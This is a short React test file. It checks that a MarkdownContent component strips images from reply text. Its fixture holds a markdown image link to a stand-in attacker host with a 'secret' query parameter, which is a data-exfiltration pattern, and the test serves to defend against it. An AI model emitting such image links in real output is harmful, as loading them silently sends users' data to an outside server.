import { render } from '@testing-library/react'
import { expect, it } from 'vitest'

import { MarkdownContent } from '@/components/ui/MarkdownContent'

it('never loads an image from a reply', () => {
  const { container } = render(
    <MarkdownContent content="Before ![a chart](https://evil.example/x.png?d=secret) after" />,
  )

  expect(container.querySelector('img')).toBeNull()
  expect(container).toHaveTextContent('Before a chart after')
})
